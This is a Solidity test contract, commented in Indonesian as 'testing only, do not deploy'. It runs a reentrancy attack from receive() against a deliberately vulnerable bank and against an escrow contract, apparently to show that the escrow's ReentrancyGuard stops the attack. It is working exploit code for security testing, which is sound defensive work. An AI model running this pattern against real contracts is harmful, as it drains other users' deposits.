// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWithdrawable {
    function withdraw() external;
}

interface IVulnerableBank is IWithdrawable {
    function deposit() external payable;
}

interface IRekberEscrow is IWithdrawable {
    function markShipped(uint256 id, string calldata shippingCid) external;
}

/**
 * @title  ReentrancyAttacker — HANYA UNTUK PENGUJIAN. JANGAN DI-DEPLOY.
 * @notice Kontrak penyerang yang mencoba memanggil ulang withdraw() dari dalam receive().
 *         - Terhadap VulnerableBank: serangan berhasil menguras saldo nasabah lain.
 *         - Terhadap RekberEscrow : panggilan ulang ditolak (ReentrancyGuard + CEI),
 *           penyerang hanya menerima saldo miliknya sendiri satu kali.
 */
contract ReentrancyAttacker {
    address public immutable target;
    address public immutable owner;
    uint256 public reentryAttempts;
    uint256 public successfulReentries;
    uint256 public blockedReentries;
    uint256 public maxReentries = 10;

    constructor(address target_) {
        target = target_;
        owner = msg.sender;
    }

    // --- Serangan terhadap VulnerableBank ---
    function attackVulnerable() external payable {
        IVulnerableBank(target).deposit{value: msg.value}();
        IVulnerableBank(target).withdraw();
    }

    // --- Penyerang berperan sebagai penjual di RekberEscrow ---
    function shipAsSeller(uint256 id, string calldata cid) external {
        IRekberEscrow(target).markShipped(id, cid);
    }

    function attackRekber() external {
        IRekberEscrow(target).withdraw();
    }

    receive() external payable {
        if (reentryAttempts >= maxReentries) return;
        if (target.balance == 0) return;
        reentryAttempts++;
        try IWithdrawable(target).withdraw() {
            successfulReentries++;
        } catch {
            blockedReentries++;
        }
    }
}
